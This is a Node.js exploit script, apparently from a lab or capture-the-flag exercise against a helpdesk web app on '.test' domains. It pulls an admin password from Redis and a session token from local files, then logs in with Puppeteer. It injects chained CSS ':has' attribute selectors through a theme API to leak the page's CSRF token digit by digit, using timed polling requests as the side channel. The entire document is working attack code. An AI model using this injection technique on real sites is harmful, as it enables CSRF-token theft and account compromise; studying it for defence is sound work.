const fs = require('fs');
const http = require('http');
const puppeteer = require('/tmp/olt-tools/node_modules/puppeteer-core');
const HELPDESK = 'http://helpdesk.tessera.test';
const FILES = 'http://files.tessera.test:8081';
const password = require('child_process').execFileSync('redis-cli', ['get', 'bootstrap:admin_password'], { encoding: 'utf8' }).trim();
const sid = fs.readFileSync('/tmp/olt-local-cookies.txt', 'utf8').split('\n').find(x => x.includes('tessera_sid')).split('\t').pop();
const token = fs.readFileSync('/tmp/olt-local-settings.html', 'utf8').match(/<code class="token">([^<]+)/)[1];
const HEX = '0123456789abcdef';
function setTheme(primary, surface) {
  return new Promise((resolve, reject) => {
    const body = JSON.stringify({ primary, surface });
    const req = http.request(HELPDESK + '/api/v1/theme', { method: 'PUT', headers: { Authorization: `Bearer ${token}`, 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(body) } }, res => { let d = ''; res.on('data', c => d += c); res.on('end', () => resolve({ status: res.statusCode, body: d })); });
    req.on('error', reject); req.end(body);
  });
}
const T = i => 600 + 150 * i;
function chain(prefix) {
  let css = 'red;background-image:var(--x,none);';
  for (let i = 0; i < 15; i++) css += `&:not(:has(input[value^="${prefix}${HEX[i]}"])){--x:url(/api/live/poll?timeout=${T(i)}&d=${i});`;
  return css;
}
(async () => {
  const browser = await puppeteer.launch({ executablePath: process.env.OLT_CHROME || '/usr/local/bin/google-chrome', headless: 'new', args: ['--no-sandbox', '--disable-dev-shm-usage'] });
  const admin = await browser.newPage();
  await admin.goto(HELPDESK + '/login');
  await admin.type('input[name=username]', 'admin'); await admin.type('input[name=password]', password);
  await Promise.all([admin.waitForNavigation(), admin.click('button[type=submit]')]);
  const real = await admin.$eval('meta[name=csrf-token]', e => e.content);
  await admin.setCookie({ name: 'tessera_sid', value: sid, domain: '.tessera.test', path: '/theme.css', url: FILES + '/' });
  const css = chain('');
  console.log('prefix', real.slice(0, 4), 'digit', real[0], 'cssLen', css.length);
  const r = await setTheme(css, 'red;');
  console.log('PUT status', r.status, r.statusCode || r.body.slice(0, 120));
  const page = await browser.newPage();
  page.on('request', q => { if (q.url().includes('/api/live/poll?timeout=')) console.log('REQ', q.url()); });
  await page.goto(HELPDESK + '/settings', { waitUntil: 'domcontentloaded' });
  await new Promise(r => setTimeout(r, 1500));
  await browser.close();
})();
